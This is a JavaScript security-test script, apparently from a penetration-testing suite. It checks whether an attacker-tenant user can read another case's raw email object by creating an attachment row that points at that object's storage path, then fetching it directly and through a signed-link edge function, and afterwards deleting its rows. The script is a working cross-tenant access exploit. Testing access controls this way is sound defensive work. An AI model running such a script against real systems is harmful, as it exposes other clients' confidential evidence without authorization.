// Variant of 04 (email_attachments.storage_path): attacker office creates an unlinked email + an
// attachment row naming another case's email-raw object, then (a) downloads it from Storage and
// (b) asks the evidence-view edge function for a signed link. Rows deleted afterwards (cascade).
// TARGET_PATH = email-raw object of a case outside the attacker's scope.
import { jwt, rest, log, short, URL_, ANON, TAG } from './lib.mjs';
const t = await jwt(process.env.ATTACKER || 'office');
const target = process.env.TARGET_PATH; if (!target) throw new Error('TARGET_PATH required');
const sha = (target.match(/([0-9a-f]{64})/) || [])[1] || '0'.repeat(64);
const get = async () => { const r = await fetch(`${URL_}/storage/v1/object/authenticated/email-raw/${target}`, { headers: { apikey: ANON, authorization: `Bearer ${t}` } }); const b = await r.arrayBuffer(); return `${r.status} ${r.headers.get('content-type')} ${b.byteLength} bytes`; };
log('read before', await get());
const em = await rest(t, 'POST', 'emails', { body: { gmail_message_id: `${TAG}-${Date.now()}`, from_address: 'sectest@example.invalid', received_at: new Date().toISOString(), subject: TAG, status: 'ignored', case_id: null }, headers: { Prefer: 'return=representation' } });
log('emails insert', em.status, em.json?.[0]?.id);
const at = await rest(t, 'POST', 'email_attachments', { body: { email_id: em.json[0].id, filename: `${TAG}.jpg`, mime_type: 'image/jpeg', storage_path: target, sha256: sha }, headers: { Prefer: 'return=representation' } });
log('email_attachments insert', at.status, at.json?.[0]?.id);
log('read after (storage)', await get());
const v = await fetch(`${URL_}/functions/v1/evidence-view`, { method: 'POST', headers: { apikey: ANON, authorization: `Bearer ${t}`, 'content-type': 'application/json' }, body: JSON.stringify({ attachment_ids: [at.json[0].id] }) });
const vj = await v.json().catch(() => null);
const url = JSON.stringify(vj).match(/https?:[^"]+/)?.[0];
log('evidence-view', v.status, short(JSON.stringify(vj).replace(/token=[^"&]+/g, 'token=<redacted>'), 200));
if (url) { const g = await fetch(url); log('GET signed link', g.status, g.headers.get('content-type'), (await g.arrayBuffer()).byteLength, 'bytes'); }
const d = await rest(t, 'DELETE', `emails?id=eq.${em.json[0].id}`, { headers: { Prefer: 'return=representation' } });
log('cleanup delete email (cascades attachment)', d.status, Array.isArray(d.json) ? d.json.length + ' row' : short(d.json));
